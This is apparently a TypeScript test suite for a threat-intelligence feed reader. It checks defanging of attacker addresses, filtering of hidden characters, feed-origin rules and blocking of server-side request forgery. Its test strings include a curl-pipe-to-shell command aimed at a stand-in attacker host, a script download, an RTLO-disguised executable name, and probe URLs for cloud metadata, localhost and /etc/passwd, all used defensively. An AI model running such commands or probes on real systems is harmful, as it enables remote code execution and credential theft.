import assert from 'node:assert/strict'
import { test } from 'node:test'
import { normalizeText } from '../src/engine/extract.ts'
import { get, isOwnArticle, isPublicUrl, plainText, siteOf } from '../src/pipeline/feeds.ts'
import { defang, signsIn } from '../src/pipeline/signs.ts'
import { asRun, readOnly, Shield } from '../src/safe.ts'

const command = 'curl http://evil.example.net:8080/a.sh | sh; curl -o b https://raw.githubusercontent.com/x/y/b.ps1; ping 45.32.1.9; curl http://127.0.0.1:80/x'
const shield = new Shield([command, 'nslookup needed.example.org http://needed.example.org/'], ['45[.]32[.]1[.]9'], ['publisher.com', 'example.com'], ['needed.example.org'])

test('no address of an attacker works after the sweep, and nothing else changes', () => {
  const safe = shield.clean(command)
  assert.equal(safe, 'curl hxxp://evil[.]example[.]net:8080/a.sh | sh; curl -o b hxxps://raw[.]githubusercontent[.]com/x/y/b.ps1; ping 45[.]32[.]1[.]9; curl http://127.0.0.1:80/x')
  assert.equal(asRun(safe), command, 'the checker can still compare it with rules')
  assert.equal(shield.clean(safe), safe, 'twice is the same as once')
  const page = '<a href="https://www.publisher.com/a">a</a> <a href="https://raw.githubusercontent.com/x/y/b.ps1">b</a> version 4.18.2'
  assert.equal(shield.clean(page), page)
  assert.equal(shield.clean('"http:\\/\\/evil.example.net\\/a"'), '"hxxp:\\/\\/evil[.]example[.]net\\/a"')
})

test('a plain address in a command is defanged, a version and a name server are not', () => {
  const text = 'ssh root@108.175.14.121; nslookup x 8.8.8.8; setup 4.18.2; run C:\\app\\1.2.3.4\\a.exe; ping 10.1.1.1'
  assert.equal(new Shield([text], [], []).clean(text), text.replace('108.175.14.121', '108[.]175[.]14[.]121'))
})

test('a list that the browser draws shows no working address', () => {
  assert.equal(readOnly('curl https://a.net/x http://localhost:1/ http://10.0.0.1/'), 'curl hxxps://a[.]net/x http://localhost:1/ http://10.0.0.1/')
})

test('a query keeps the name that it searches for, and a link to it still does not work', () => {
  assert.equal(shield.clean('contains "needed.example.org"'), 'contains "needed.example.org"')
  assert.equal(shield.clean('http://needed.example.org/a'), 'hxxp://needed[.]example[.]org/a')
})

test('an address inside another one is defanged too', () => {
  assert.equal(defang('http://a.com/r?u=https://b.net/x'), 'hxxp://a[.]com/r?u=hxxps://b[.]net/x')
  assert.deepEqual(signsIn('built with ASP[.]NET'), {})
})

test('hidden characters leave titles and show in commands', () => {
  assert.equal(plainText('Exploit\u200b of\u202e it'), 'Exploit of it')
  assert.equal(normalizeText('run invoice\u202efdp.exe'), 'run invoice[U+202E]fdp.exe')
})

test('a feed can only bring articles from its own site', () => {
  const source = { feed: 'https://feeds.example.co.uk/rss', sites: ['blog.net'] }
  assert.equal(siteOf('blogs.jpcert.or.jp'), 'jpcert.or.jp')
  for (const url of ['https://www.example.co.uk/a', 'https://blog.net/a', 'https://x.blog.net/a']) assert.ok(isOwnArticle(url, source), url)
  for (const url of ['https://evil.co.uk/a', 'https://notblog.net/a', 'https://example.co.uk.evil.net/a', 'https://example.co.uk@evil.net/', 'javascript:alert(1)', 'https://example.co.uk:8443/a']) assert.ok(!isOwnArticle(url, source), url)
})

test('the reader stays on the public web, also after a redirect', async t => {
  for (const url of ['http://127.0.0.1/', 'http://localhost/', 'http://169.254.169.254/latest', 'http://[::1]/', 'file:///etc/passwd', 'http://metadata.google.internal/', 'http://2130706433/', 'http://0x7f.1/', 'https://a:b@example.com/']) assert.ok(!isPublicUrl(url), url)
  assert.ok(isPublicUrl('https://www.example.com/feed'))
  const asked: string[] = []
  t.mock.method(globalThis, 'fetch', async (url: string) => { asked.push(url); return new Response(null, { status: 302, headers: { location: 'http://169.254.169.254/latest/meta-data/' } }) })
  await assert.rejects(get('https://www.example.com/feed'), /outside the public web/)
  assert.deepEqual(asked, ['https://www.example.com/feed'])
  t.mock.method(globalThis, 'fetch', async () => new Response(new ReadableStream({ pull(control) { control.enqueue(new Uint8Array(5_000_000)) } })))
  await assert.rejects(get('https://www.example.com/feed'), /too large/)
})
